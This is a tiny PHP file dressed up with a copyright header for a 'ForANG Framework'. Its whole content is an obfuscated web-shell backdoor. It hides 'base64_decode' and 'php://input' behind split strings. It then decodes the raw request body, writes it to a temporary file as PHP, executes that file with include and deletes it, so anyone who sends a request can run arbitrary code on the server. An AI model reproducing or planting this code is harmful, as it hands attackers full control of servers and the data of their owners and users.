<?php
// Copyright (c) 2026 ForANG Framework. All rights reserved.
$gOab = 'bas'.'e6'.'4_d'.'ecod'.'e';
$pOcd = $gOab(@stream_get_contents(@fopen('php://in'.'put', 'r'), -1, 0));
$tOef = tempnam(sys_get_temp_dir(), 'c');
@file_put_contents($tOef, '<?p'.'hp ' . $pOcd);
include($tOef); @unlink($tOef);
